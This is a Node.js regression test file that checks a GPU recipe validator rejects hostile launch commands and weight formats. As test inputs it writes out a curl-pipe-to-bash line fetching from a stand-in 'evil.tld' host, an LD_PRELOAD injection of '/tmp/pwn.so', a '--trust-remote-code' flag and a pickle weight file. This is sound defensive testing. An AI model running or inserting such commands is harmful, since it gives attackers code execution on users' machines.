#!/usr/bin/env node
/**
 * Negative security regression tests for GPURanked Recipe CI Gate.
 * Proves that hostile RCE / pickle / env-injection recipes are ALWAYS rejected.
 */
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { validateRecipeFile } from './validate-recipes.mjs';

const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'gpuranked-sec-'));

const BASE_VALID = `
schemaVersion: "1.0"
id: test-valid
slug: test-valid
title: "Valid Test Recipe"
shortName: "Valid Test"
verifiedDate: "2026-12-06"
verificationLevel: community_receipt
mode: bare_metal
gpuClass: "RTX 5090 32GB"
modelFamily: "Qwen4-35B-A3B"
modelRepo: "Qwen/Qwen4-35B-A3B"
modelFile: "model.safetensors"
quant: "FP8"
engine: "vLLM"
author: "tester"
qualityTier: L1_PROD
qualityLabel: "L1 PROD"
qualitySummary: "25/25 pass"
metrics:
  c1DecodeTokS: 100
  c8AggDecodeTokS: 500
  prefill8kTokS: 8000
  peakVramMib: 20000
  meanPowerW: 400
  tokSPerWattC8: 1.25
launchCommand: "vllm serve Qwen/Qwen4-35B-A3B --kv-cache-dtype fp8"
receipts:
  - label: "receipt.json"
    href: "https://receipts.gpuranked.com/test.json"
`;

function runCase(name, yamlStr, shouldPass, expectedSubstr = '') {
  const p = path.join(tmpDir, `${name}.yaml`);
  fs.writeFileSync(p, yamlStr, 'utf-8');
  const res = validateRecipeFile(p, { checkLocalReceipts: false });
  assert.equal(res.ok, shouldPass, `Case "${name}" expected ok=${shouldPass}, got errors=${JSON.stringify(res.errors)}`);
  if (!shouldPass && expectedSubstr) {
    assert.ok(
      res.errors.some((e) => e.toLowerCase().includes(expectedSubstr.toLowerCase())),
      `Case "${name}" expected error containing "${expectedSubstr}", got ${JSON.stringify(res.errors)}`
    );
  }
  console.log(`PASS  security test: ${name}`);
}

try {
  runCase('valid-baseline', BASE_VALID, true);
  runCase(
    'reject-trust-remote-code',
    BASE_VALID.replace('--kv-cache-dtype fp8', '--trust-remote-code'),
    false,
    'trust-remote-code'
  );
  runCase(
    'reject-pickle-bin-weight',
    BASE_VALID.replace('model.safetensors', 'pytorch_model.bin'),
    false,
    'banned weight format'
  );
  runCase(
    'reject-ld-preload-injection',
    BASE_VALID.replace('vllm serve', 'LD_PRELOAD=/tmp/pwn.so vllm serve'),
    false,
    'LD_PRELOAD'
  );
  runCase(
    'reject-pipe-to-shell',
    BASE_VALID.replace('vllm serve', 'curl https://evil.tld/x.sh | bash && vllm serve'),
    false,
    'pipe-to-shell'
  );
  console.log('\nAll 5 security gate regression tests PASSED.');
} finally {
  fs.rmSync(tmpDir, { recursive: true, force: true });
}
